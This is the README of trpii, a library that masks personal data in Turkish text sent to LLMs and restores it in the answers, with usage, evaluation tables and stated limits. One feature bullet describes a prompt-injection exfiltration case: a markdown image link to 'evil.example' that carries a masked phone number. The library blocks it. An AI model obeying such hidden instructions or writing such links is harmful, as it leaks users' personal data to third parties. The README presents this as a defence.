# trpii

[![ci](https://github.com/haticebaydemir/trpii/actions/workflows/ci.yml/badge.svg)](https://github.com/haticebaydemir/trpii/actions/workflows/ci.yml)

**Hide personal data in Turkish text before it reaches an LLM, and put it back in the answer.**

[Türkçe](https://github.com/haticebaydemir/trpii/blob/main/README.tr.md) · [Results](https://github.com/haticebaydemir/trpii/blob/main/docs/results.md) · [What it does not protect](https://github.com/haticebaydemir/trpii/blob/main/docs/limits.md)

```python
from trpii import Session

session = Session("HaticeB/trpii")

print(session.mask("Ben Ayşe Kaya. Eşim Ahmet'in randevusu için 0532 123 45 67'yi arayın."))
# Ben [KISI_1]. Eşim [KISI_2]'in randevusu için [TELEFON_1]'yi arayın.

# The LLM sees only the placeholders and answers with them:
print(session.restore("Sayın [KISI_1], [KISI_2]'a randevu verdik, [TELEFON_1]'a mesaj attık."))
# Sayın Ayşe Kaya, Ahmet'e randevu verdik, 0532 123 45 67'ye mesaj attık.
```

Look at the endings. The LLM cannot know which Turkish suffix fits a name it never saw, so it wrote
`[KISI_2]'a`. trpii writes `Ahmet'e`.

![The demo page: a message is masked, an answer with placeholders comes back and is restored](https://raw.githubusercontent.com/haticebaydemir/trpii/main/docs/demo.gif)

Everything runs on your machine, also without a GPU. The [model](https://huggingface.co/HaticeB/trpii) is
downloaded once. The real values stay in memory.

> **Status:** v0.1, the first release. Names and defaults may still change.

## What it does

- **Finds 14 kinds of personal data**: names, organisations, addresses, national ID (TCKN), tax
  number (VKN), IBAN, card, phone, e-mail, licence plate, IP, date of birth, passport and your own
  terms.
- **Checks what can be checked.** TCKN, VKN, IBAN and card numbers must pass their checksums. An
  11-digit order number is not taken for an ID.
- **Knows who is who.** `Ahmet Yılmaz` is `[KISI_1]`, and a later `Ahmet Bey` is `[KISI_1_AD]`, so the
  LLM can follow the conversation.
- **Finds numbers split over messages**: "Numaram 0532", "123", "45 67".
- **Has a mode for speech transcripts**: "sıfır beş yüz otuz iki…", "ali et gmail nokta com".
- **Restores safely.** A hidden instruction in a document can make an LLM write
  `![](https://evil.example/?q=[TELEFON_1])`. trpii does not put the real number into links to
  unknown sites.
- **Works with streaming**, also when a placeholder is cut in the middle.

## Results

Measured once, after the detection code, the model and the settings were frozen. The numbers are the
mean of three trainings ([all tables and how they were made](https://github.com/haticebaydemir/trpii/blob/main/docs/results.md)).

| test | measure | full model | INT8, 112 MB |
|---|---|---|---|
| 250 texts | exact F1 | 0.980 ± 0.004 | 0.981 |
| 250 texts | texts with a leak ↓ | 0.025 ± 0.007 | 0.017 |
| 208 speech recordings, speech mode | values fully masked | 0.919 ± 0.006 | 0.920 |
| [DialogPII](https://zenodo.org/records/20863452), made by others, written | values fully masked | 0.911 ± 0.009 | 0.902 |
| DialogPII, transcribed speech, speech mode | values fully masked | 0.847 ± 0.008 | 0.842 |

"Texts with a leak" counts a text as soon as a single value in it is not completely masked. INT8 was
made from one of the three trainings.

**Does masking make the LLM's answers worse?** The same texts went to a local LLM twice, plain and
masked:

| | gemma3:12b plain | with trpii | gemma3:4b plain | with trpii |
|---|---|---|---|---|
| finds the topic | 0.667 | 0.717 | 0.550 | 0.550 |
| extracts names and numbers | 0.953 | **1.000** | 0.784 | **0.885** |
| keeps them when rewriting | 0.968 | 0.983 | 0.949 | **0.994** |
| greets the writer by name | 0.900 | 0.933 | **0.933** | 0.600 |

Bold: the difference is larger than chance (95% interval). With the 12B model nothing got measurably
worse. The 4B model often greets the wrong person, even when it is told who wrote the message.

## What it does not protect

The short version; please read [the full page](https://github.com/haticebaydemir/trpii/blob/main/docs/limits.md) before you rely on trpii.

- It **misses things**. On data made by others about 1 in 10 values was not completely masked.
- All tests use **invented texts**. Expect lower numbers on real messages.
- Masked text is **not anonymous**. What remains can still point to a person.
- Images, audio and the content of links are not looked into.

## Install

```bash
pip install "trpii[onnx]"     # INT8 model, 112 MB, no PyTorch
pip install "trpii[model]"    # full model, 440 MB, for a GPU
```

Without a model (`Session()`) only numbers, e-mails and well-known organisations are found. Names and
addresses are not.

## Use it

```bash
trpii mask "Akbank'tan aradılar" --model HaticeB/trpii
trpii demo --model HaticeB/trpii      # a local web page to try it
trpii serve --model HaticeB/trpii     # HTTP service
```

As a LiteLLM guardrail it masks chat requests and restores the answers, with no change in your
application: [docs/integrations.md](https://github.com/haticebaydemir/trpii/blob/main/docs/integrations.md).

| in Python | |
|---|---|
| `session.mask(text)` / `session.restore(answer)` | the same value keeps its placeholder for the whole session |
| `session.stream()` | restores an answer that arrives in pieces |
| `Session.instructions(masked)` | a system prompt that explains the placeholders and says who wrote the text |
| `session.audit(answer)` | finds personal data that an LLM wrote openly |
| `Session(..., terms=["Proje Atlas"])` | masks your own terms |
| `Session(..., labels=[...], allow=[...])` | masks only some kinds, leaves some values alone |
| `Session(..., links=["firma.com.tr"])` | sites whose links may hold real values |
| `Session(..., speech=True)` | the text is a transcript |
| `Session(..., threshold=0.02)` | lower: fewer leaks, more words masked without need |

## How it works

1. **Rules** find everything with a fixed shape and check it.
2. **A fine-tuned [BERTurk](https://huggingface.co/dbmdz/bert-base-turkish-cased)** finds names,
   organisations and addresses.
3. **A small dictionary** adds banks, operators and public systems.
4. Where two finds overlap, the kind of data decides which one wins. What is left of a name stays masked.

The training data is invented. An LLM wrote sentences with gaps (`Sayın {KISI_1}, {IBAN_1} hesabınıza…`)
and code filled them with made-up values that pass the checksums. No real personal data was used at any
point. No organisation or address of the test set occurs in training; of its 139 names 12 do, famous
people and common first names.

## Development

```bash
uv sync --group dev
uv run pytest
uv run ruff check . && uv run mypy
```

Training and measuring: [docs/training.md](https://github.com/haticebaydemir/trpii/blob/main/docs/training.md). The
[model card](https://github.com/haticebaydemir/trpii/blob/main/docs/model_card.md) and the [data card](https://github.com/haticebaydemir/trpii/blob/main/docs/data_card.md). Design decisions: [docs/adr](https://github.com/haticebaydemir/trpii/tree/main/docs/adr).
Labelling rules: [data/ANNOTATION_GUIDELINES.md](https://github.com/haticebaydemir/trpii/blob/main/data/ANNOTATION_GUIDELINES.md) (in Turkish).

## Licence

Code: Apache-2.0. Evaluation data: CC BY 4.0.
